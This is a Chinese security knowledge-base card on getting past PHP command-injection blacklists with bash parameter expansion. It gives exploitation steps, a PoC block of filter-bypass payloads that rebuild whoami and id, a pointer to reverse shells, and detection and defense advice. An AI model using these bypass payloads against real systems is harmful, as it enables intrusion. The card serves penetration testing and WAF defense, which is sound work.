---
id: web-php-rce-command-name-blacklist-bash-param-expansion-compose
title: 命令名黑名单下的 Bash 参数展开拼装：间接引用/数组/切片/位置参数/前后缀裁剪/替换/命令替换把被禁命令拆成无害片段
type: scenario
domain: web
path: web/php/rce
technique: bash-parameter-expansion-command-name-blacklist-bypass
tags:
- php
- rce
- command-injection
- waf-bypass
- shell
- bash
- parameter-expansion
- obfuscation
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1136
  verified_at: '2026-12-13T08:47:36+08:00'
  notes: 已对照39张图片与全文核对：间接展开/前缀匹配/数组/切片/set --位置参数/#与%裁剪/模式替换/诱饵运算符/declare -x/$_/引号反斜杠/$(ls)与$(cat)二次执行均有原文请求与回显对应；既有equivalent-rewrites卡只覆盖拼接引号反斜杠位置参数编码通配符替代命令，本卡bash参数展开家族与命令替换输出执行机制不同，独立价值成立；无比赛名与source字段；原文环境版本PHP7.4.33/8.2.0为测试环境未填affected_versions；未本机复跑
url: /docs/web/php/rce/web-php-rce-command-name-blacklist-bash-param-expansion-compose/
draft: false
kb_aliases:
- 间接展开绕过命令黑名单
- ${!name} 变量间接引用
- ${!prefix@} 前缀匹配
- set -- 位置参数拼命令
- 数组元素拼接命令名
- 字符串切片拼命令名
- ${var#*.} 前后缀裁剪
- ${var//pat/} 模式替换
- 命令替换输出当命令执行
- whoami 关键词黑名单绕过
---

## 一句话结论

当命令注入防护只按字面量黑名单拦截命令名（如 `whoami`、`id`、`cat`）时，bash 的变量间接展开 `${!name}`、前缀匹配 `${!prefix@}`、数组元素、子串切片、`set --` 位置参数、前后缀裁剪 `${var#*.}` 与模式替换 `${var//pat/}` 等可在过滤之后现场拼出被禁命令名；命令替换 `$(ls)`/`$(cat file)` 还能把目录中的文件名或文件内容直接当作命令执行，请求原文中不出现完整关键字。

## 原理

- **过滤与解析的时间差**：WAF/黑名单匹配的是请求原文或拼接后的命令字符串；bash 在执行前才做参数展开、分词、引号去除与路径展开。过滤层看不懂 `$` 展开后的结果，执行层照常还原出被禁命令。
- **变量间接展开**：`var1=i;name=var1;${!name}` 把 `name` 的值 `var1` 当作变量名再取一次，得到 `i`；`${!prefix@}` / `${!prefix*}` 匹配所有以 `prefix` 开头的变量名（或值），可把 `wh`、`o`、`ami` 分别命中后拼出 `whoami`。Bash 手册明确该行为为 indirect expansion，感叹号必须紧跟左大括号。
- **数组元素**：`names=("i" "d")` 后 `${names[0]}${names[1]}` 拼接数组元素；同理可把任意被禁命令拆进多个下标。
- **子串切片**：`${string:offset:length}` 从无关键字的长串中截取片段，如 `string=who123esaxami` 取 `${string:0:3}`（who）与 `${string:10:12}`（ami）拼成 whoami；数组元素同样可切片 `${names[0]:0:3}`。
- **位置参数**：`set -- <string>` 把字符串设为 `$1`，`${:3:3}${:9:3}` 对位置参数做切片（空参数名等价于 `$@`）；也可 `set -- w h o a m i` 后 `$1$2$3$4$5$6` 直接按参数逐字拼接。
- **前后缀裁剪**：`${var#*.}` 删除最短匹配 `*.` 的前缀、`${var##*.}` 删除最长前缀；`${var%.*}`/`${var%%.*}` 删除后缀。`var="example.who"; ${var#*.}` 得到 `who`，用两个变量分别裁出 who、ami 再拼接。
- **模式替换**：`${var/pat/}` 删除第一个匹配、`${var//pat/}` 删除全部匹配、`${var/#pat/x}` 只在开头替换、`${var/%pat/x}` 只在结尾替换；如 `var1=w123ho123am123i; ${var1//123/}` 得到 whoami。
- **诱饵运算符**：`${ff?word}`/`${ff-word}` 在变量已定义时只展开变量值，word 仅用于未定义时的报错/默认值，因此 `ff=whoa;${ff?666...}mi` 输出 whoami——中间的大段数字不进入结果但能打断过滤器的关键字匹配。
- **其它来源**：`declare -x VAR=...` 定义环境变量后拼接；`$_` 是上一条命令的最后一个参数（`c=ami;who$_` → whoami）；空引号对 `who""ami`、`who''ami`、空命令替换对 `who``ami` 以及单个反斜杠 `w\h\o\a\m\i` 都在词法阶段被去掉，最终仍是 whoami。
- **命令替换输出二次执行**：`$(...)` 的输出会被按 IFS 切分并放回命令行，若 `$()` 位于命令位置，第一个词就成为要执行的命令。`$(ls <dir>)` 在目录中存在名为 `whoami` 的文件时执行 whoami；`$(cat <file>)` 在文件内容为 `id` 等命令时执行该内容——请求里无需出现被禁关键字。

## 触发条件

- 存在命令注入/代码执行 sink（PHP `system`/`exec`/`shell_exec`/反引号等经 shell 执行），攻击者可控字符串进入 shell。
- 防护是对原文做命令名/关键字黑名单或正则，没有过滤 `$`、`{`、`}`、`(`、`)` 等展开所需字符，也未在执行前做 shell 解析/规范化。
- 目标 shell 为 bash（`${!name}`、数组、`set --`、`${var:off:len}`、`${var/pat/repl}`、`${!prefix@}` 为 bash 特性/扩展；纯 POSIX sh 不支持全部写法）。
- 拼装用的短片段（who、ami、i、d 等）本身不命中黑名单；命令回显可观察或可外带（盲注）。
- `$(ls)`/`$(cat file)` 变体要求允许命令替换，且目标目录有匹配文件名或文件内容就是所需命令。

## 利用步骤

1. 探测 sink 与过滤：提交 `;id`、`$(id)`、`whoami`，区分命令名被禁、`$`/括号被禁还是分隔符被禁，确认回显方式。
2. 把目标命令拆成 2–3 个不命中黑名单的片段（如 who/ami、i/d、wh/o/ami），优先选择最简机制：
   - 变量间接展开 `${!name}` 或其前缀匹配形式；
   - 数组下标 `${names[0]}`；
   - 子串切片 `${string:off:len}`；
   - `set --` + `$1$2...` 或 `${:off:len}`；
   - 前后缀裁剪 `${var#*.}`、模式替换 `${var//pat/}`。
3. 若花括号/美元符被拦，退回引号、空反引号与反斜杠插入（`who""ami`、`who``ami`、`w\h\o\a\m\i`）。
4. 若允许 `$()`，且目标机存在可控目录/文件：用 `$(ls dir)` 让文件名成为命令，或用 `$(cat file)` 让文件内容成为命令。
5. 以 `id`/`whoami` 输出验证命令确实执行；无回显时改用 DNS/HTTP 外带或写文件。
6. 组合卡片 B 的分隔/路径手法继续读取敏感文件或反弹 shell。

## PoC

```bash
# 以下均以 whoami / id 为目标，原文在 PHP cmd 参数中逐条验证有回显

# 变量间接展开
var1=i;name=var1;${!name}d                          # id
wh=wh;o=o;ami=am;${!wh@}${!o@}${!ami@}              # whoami（前缀匹配，配 ${!wh*} 亦可）

# 数组与切片
names=("i" "d");${names[0]}${names[1]}              # id
string=who123esaxami;${string:0:3}${string:10:12}   # whoami

# set -- 位置参数
set -- 123who456ami;${:3:3}${:9:3}                  # whoami
c=set -- w h o a m i;$1$2$3$4$5$6                   # whoami

# 前后缀裁剪与模式替换
var="example.who";var1="example.ami";${var#*.}${var1#*.}   # whoami
var1=w123ho123am123i;${var1//123/}                  # whoami
var1=123ami;${var1/#123/who}                        # whoami

# 诱饵运算符：问号后的大段内容不进入结果
ff=whoa;${ff?6666666666666666666}mi                 # whoami

# 环境变量 / $_
declare -x VARIABLE_NAME2="wh";declare -x VARIABLE_NAME3="oami";$VARIABLE_NAME2$VARIABLE_NAME3   # whoami
c=ami;who$_                                         # whoami（$_ 为上一条命令最后参数）

# 引号 / 空命令替换 / 反斜杠插入
whoam''i; who""ami; who``ami; w\h\o\a\m\i           # 均为 whoami

# 命令替换输出当命令执行
$(ls /Users/niubi/Desktop/jdbctest/test)            # 目录中存在 whoami 文件时执行之
$(cat /Users/niubi/Desktop/jdbctest/test/whoami)    # 文件内容为 id 等命令时执行之
```

## 变体与关联

- **与已有黑名单改写卡的关系**：库内 `web-php-rce-command-name-blacklist-equivalent-rewrites` 已覆盖变量赋值直接拼接、引号、反斜杠、`$1/$@` 占位、base64/xxd/printf 编码、通配符与替代命令；本卡补充的是 bash 专有参数展开家族（`${!name}`、`${!prefix@}`、数组、`${var:off:len}`、`set --`、`${var#pat}`/`${var%pat}`、`${var/pat/repl}`、`$_`）与 `$()` 输出二次执行，机制不同且可与既有手法组合。
- **同原理不同场景**：`ai-security-agent-security-bash-expansion-glob-command-filter-bypass` 讲的是 Bash 展开与检测层解析深度差（Agent 命令检测）；`ctf-web-shell-variable-herestring-no-alnum-command` 用 `${!#}` 等变量间接做无字母数字构造，可互相参考。
- **空命令替换与 `who*ami`**：空反引号对被删除；`who**ami`/`who*ami` 依赖当前目录存在匹配文件名（如预先落地一个 whoami 脚本），否则按字面命令找不到——通配符路径展开的同类用法见卡片 B。
- **边界**：过滤 `$`/`{`/`}`/`(`/`)` 可废掉大部分写法；若过滤在 shell 层（AST/白名单、escapeshellarg）则全部失效。

## 检测与防御

- **根因防御**：不要用字符串黑名单；用 `escapeshellarg`/`escapeshellcmd` 或参数化 API（`proc_open` 数组形式），白名单校验输入（如 IP 用 `filter_var`），必要时 `disable_functions`。
- **检测特征**：请求/命令串中出现 `${!`、`${var:off:len}`、`${var#`、`${var%`、`${var/`、`set --`、数组赋值与下标展开、`declare -x`、`$()` 出现在命令位置并包裹 `ls`/`cat` 等列举命令、短变量名拼接命令等，均为高可疑特征。
- **WAF 侧**：先做 shell 解析（bashlex/tree-sitter-bash）再做白名单/危险结构检查；对 `$`、反引号、`set`、`declare` 等展开与内建命令做限制并要求人工确认。
